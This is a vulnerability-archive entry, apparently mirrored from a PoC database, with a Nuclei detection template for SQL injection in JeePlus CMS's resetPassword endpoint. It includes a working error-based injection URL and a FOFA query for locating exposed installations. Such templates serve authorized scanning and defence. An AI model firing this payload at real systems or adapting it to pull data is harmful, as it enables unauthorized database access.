---
title: 'jeeplus-cms-resetpassword-sqli: JeePlus CMS - SQL Injection'
cve: ''
severity: 高危
type: ''
vendor: jeeplus
product: JeePlus CMS
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml
biupoc_url: https://poc.biu.life/ti/lT3sOly6uLWPU61cMx-jR1vBadcUPb4oU3DoautNXzil3gWUOTxdOyp1OVOwD-VthbnRitq-uxMNuI_5jZaTGbUJJnnvONnk2uuuoI2m2DbmzA
references:
- https://cn-sec.com/archives/2997806.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml
- https://s4e.io/tools/jeeplus-cms-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
---

# jeeplus-cms-resetpassword-sqli: JeePlus CMS - SQL Injection

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lT3sOly6uLWPU61cMx-jR1vBadcUPb4oU3DoautNXzil3gWUOTxdOyp1OVOwD-VthbnRitq-uxMNuI_5jZaTGbUJJnnvONnk2uuuoI2m2DbmzA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：JeePlus CMS
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

A SQL injection vulnerability exists in the JeePlus low-code development platform, allowing attackers to manipulate database queries.This can lead to unauthorized data access, modification, or potential compromise of the application.

## PoC

```yaml
id: jeeplus-cms-resetpassword-sqli

info:
  name: JeePlus CMS - SQL Injection
  author: WingBy_fkalis
  severity: high
  description: |
    A SQL injection vulnerability exists in the JeePlus low-code development platform, allowing attackers to manipulate database queries.This can lead to unauthorized data access, modification, or potential compromise of the application.
  reference:
    - https://github.com/wy876/wiki/blob/main/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0/JeePlus%E4%BD%8E%E4%BB%A3%E7%A0%81%E5%BC%80%E5%8F%91%E5%B9%B3%E5%8F%B0%E5%AD%98%E5%9C%A8SQL%E6%B3%A8%E5%85%A5%E6%BC%8F%E6%B4%9E.md
    - http://www.cstam.oyg.cn/detail/429410
  classification:
    cwe-id: CWE-89
  metadata:
    verified: true
    max-request: 1
    fofa-query: body="jeeplus.js" && body="/static/common/"
  tags: jeeplus,jeecg,sqli,vuln

variables:
  num: "999999999"

http:
  - method: GET
    path:
      - "{{BaseURL}}/a/sys/user/resetPassword?mobile=13588888888%27and%20(updatexml(1,concat(0x7e,(select%20md5({{num}})),0x7e),1))%23"

    matchers:
      - type: dsl
        dsl:
          - "status_code == 200"
          - "contains_all(body,'c8c605999f3d8352d7bb792cf3fdb25', 'XPATH')"
        condition: and
# digest: 4a0a00473045022100b3da37d78538d185fa20912b3d6a4f0eb81f637d812434816ad2d0f430e18b9702205ec8d84c50ee20980f6ee58a84aa70ec031071b130d4f785093c40858b6e49b7:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jeeplus-cms-resetpassword-sqli-jeeplus-cms-sql-injection.yaml`](../../pocs/2025/2025_jeeplus-cms-resetpassword-sqli-jeeplus-cms-sql-injection.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml
- https://cn-sec.com/archives/2997806.html
- https://github.com/runZeroInc/nuclei-templates/blob/main/http/vulnerabilities/other/jeeplus-cms-resetpassword-sqli.yaml
- https://s4e.io/tools/jeeplus-cms-sql-injection
- https://newreleases.io/project/github/projectdiscovery/nuclei-templates/release/v10.1.2
